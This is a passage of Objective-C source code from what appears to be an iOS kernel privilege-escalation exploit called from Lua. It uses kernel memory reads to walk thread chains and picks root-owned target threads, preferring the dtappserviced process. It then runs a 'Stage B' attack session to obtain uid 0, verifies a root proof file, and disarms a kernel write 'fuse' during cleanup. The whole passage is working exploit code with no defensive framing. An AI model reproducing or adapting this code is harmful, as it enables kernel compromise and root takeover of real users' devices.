                                                    nPool++;
                                                }
                                                uint64_t nxt = RA4ReadPtr(cur + RA4_THREAD_CHAIN_NEXT);
                                                if (!RA4IsKptr(nxt) || nxt == cur || nxt == hl) break;
                                                cur = nxt;
                                            }
                                        }
                                        // Pick highest-ranked untried valid candidate; re-sort only among untried? Pool stays ordered,
                                        // appended dtappserviced threads get priority scan below via explicit dtappserviced-first pass.
                                        int chosen = -1;
                                        // Pass 1: dtappserviced untried candidates first (newly appended ones included)
                                        for (int pass = 0; pass < 2 && chosen < 0; ++pass) {
                                            for (int k = 0; k < nPool; ++k) {
                                                int isDtApp = (strcmp(pool[k].comm, "dtappserviced") == 0) ? 1 : 0;
                                                if (pass == 0 && !isDtApp) continue;
                                                if (pass == 1 && isDtApp) continue;
                                                BOOL tr = NO;
                                                for (int t = 0; t < triedN; ++t) if (triedThr[t] == pool[k].thr) { tr = YES; break; }
                                                if (tr) continue;
                                                if (RA4Read32Val(pool[k].thr + RA4_THREAD_CTID) != pool[k].ctid) continue;
                                                if (RA4ReadPtr(pool[k].thr + RA4_THREAD_T_TRO) != pool[k].tro) continue;
                                                if ((RA4Read32Val(pool[k].thr + RA4_THREAD_OPTIONS) & RA4_TH_IN_MACH_EXC) != 0) continue;
                                                chosen = k; break;
                                            }
                                        }
                                        if (chosen < 0) {
                                            RHFileLog(@"[RA4] no more fresh untried root candidates");
                                            break;
                                        }
                                        uint64_t tTask = pool[chosen].task;
                                        uint64_t dtThread = pool[chosen].thr;
                                        uint64_t dtTro = pool[chosen].tro;
                                        uint32_t tPid = pool[chosen].pid;
                                        triedThr[triedN] = dtThread;
                                        if (triedN < 16) triedN++; else break;
                                        uint32_t dtSlide = RA4Read32Val(tTask + slideOff);
                                        NSMutableDictionary *sb = [NSMutableDictionary dictionary];
                                        sb[@"cand_index"] = @(chosen);
                                        sb[@"attempt_no"] = @(ai);
                                        sb[@"tried_comm"] = [NSString stringWithUTF8String:pool[chosen].comm];
                                        sb[@"tried_pid"] = @(tPid);
                                        sb[@"tried_ctid"] = @(pool[chosen].ctid);
                                        sb[@"tried_sb_minus1"] = @(pool[chosen].sbMinus1);
                                        sb[@"tried_act_hits"] = @(pool[chosen].activeHits);
                                        sb[@"tried_proc_act"] = @(pool[chosen].procActiveHits);
                                        gRA4FirstGuardMsOverride = (strcmp(pool[chosen].comm, "dtappserviced") == 0) ? 4500 : 6000;
                                        RHFileLog([NSString stringWithFormat:@"[RA4] Stage B V4M attempt %d %s pid=%u ctid=%u thread=0x%llx",
                                            ai, pool[chosen].comm, tPid, pool[chosen].ctid, dtThread]);
                                        BOOL sbOk = RA4RunOneSession(sb, nil, @"stageB", 1,
                                            selfTask, 0, dtThread, tTask, dtTro,
                                            tPid, localSlide, dtSlide, proofPath);
                                        if (sb[@"getuid"]) {
                                            uint32_t ru = [sb[@"getuid"] unsignedIntValue];
                                            uint32_t reu = [sb[@"geteuid"] unsignedIntValue];
                                            if (ru < bestRuid) { bestRuid = ru; bestReuid = reu; }
                                        }
                                        [attempts addObject:sb];
                                        bestSb = sb;
                                        RHFileLog([NSString stringWithFormat:@"[RA4] Stage B V4M attempt %d done ok=%d guard_received=%d uid=%@ euid=%@",
                                            ai, sbOk, [sb[@"guard_received"] boolValue], sb[@"getuid"] ?: @"nil", sb[@"geteuid"] ?: @"nil"]);
                                        if (sbOk) { anyOk = YES; break; }
                                        BOOL cleanOwnPrev = ([sb[@"helper_joined"] boolValue] && [sb[@"wake_joined"] boolValue] && [sb[@"dummy_mutex_safe"] boolValue]);
                                        if ([sb[@"guard_received"] boolValue] || !cleanOwnPrev) {
                                            RHFileLog(@"[RA4] stop root sweep (guard received or own cleanup not clean)");
                                            break;
                                        }
                                    }
                                    if (bestSb) res[@"stageB"] = bestSb;
                                    // Local independent verification of /private/var/root/ra_uid0_proof.txt via reversible A-05 sbx
                                    NSString *tokStr = bestSb[@"token"] ?: @"RA4UID0_";
                                    NSDictionary *lv = RA4VerifyRootFileLocal(tokStr);
                                    res[@"local_root_file_verify"] = lv;
                                    if ([lv[@"local_proof_ok"] boolValue]) {
                                        anyOk = YES;
                                        res[@"stageB_uid0_local_proven"] = @YES;
                                    }
                                    res[@"stageB_ok"] = @(anyOk);
                                    if (bestRuid != UINT32_MAX) {
                                        res[@"best_remote_getuid"] = @(bestRuid);
                                        res[@"best_remote_geteuid"] = @(bestReuid);
                                    }
                                }
                            } else {
                                res[@"stageB_skipped"] = @"Stage A did not pass cleanly; external target untouched";
                            }
                        }
                    }
                }
            }
        }
    } @catch (NSException *ex) {
        err = ex.reason ?: @"ObjC exception";
    } @finally {
        // Disarm fuse via ONE 8B store (both fields together), then official close in all cases.
        if (fuseActive && so) {
            BOOL disarmed = RA4WriteFusePair(so, origUC, origRetain);
            res[@"fuse_disarmed"] = @(disarmed);
        }
        BOOL cok = YES, actAfter = NO;
        if (sHostCtx) {
            @try {
                cok = [sHostCtx closeA15HostSessionWithError:nil];
                actAfter = [sHostCtx isStableSocketCarrierActive];
            } @catch (NSException *cex) { cok = NO; }
        }
        res[@"close_clean_verified"] = @(cok && !actAfter);
        res[@"active_after"] = @(actAfter ? 1 : 0);
        res[@"unsafe_krw_after"] = @(atomic_load(&gUnsafeKrwAllowed));
        res[@"elapsed_ms"] = @((RHNowNs() - t0) / 1000000ULL);
        res[@"ok"] = @( [res[@"stageA_ok"] boolValue] && (onlyStageA || [res[@"stageB_ok"] boolValue]) && cok && !actAfter && !err );
        if (openLog && !res[@"fuse_ok"]) res[@"open_log"] = openLog;
        if (err) { res[@"error"] = err; RHFileLog([NSString stringWithFormat:@"[RA4] v4n end error=%@", err]); }
        else RHFileLog([NSString stringWithFormat:@"[RA4] v4n end clean close ok=%d", cok]);
    }
    NSData *j = [NSJSONSerialization dataWithJSONObject:res options:0 error:nil];
    lua_pushlstring(L, (const char *)j.bytes, j.length);
    return 1;
}
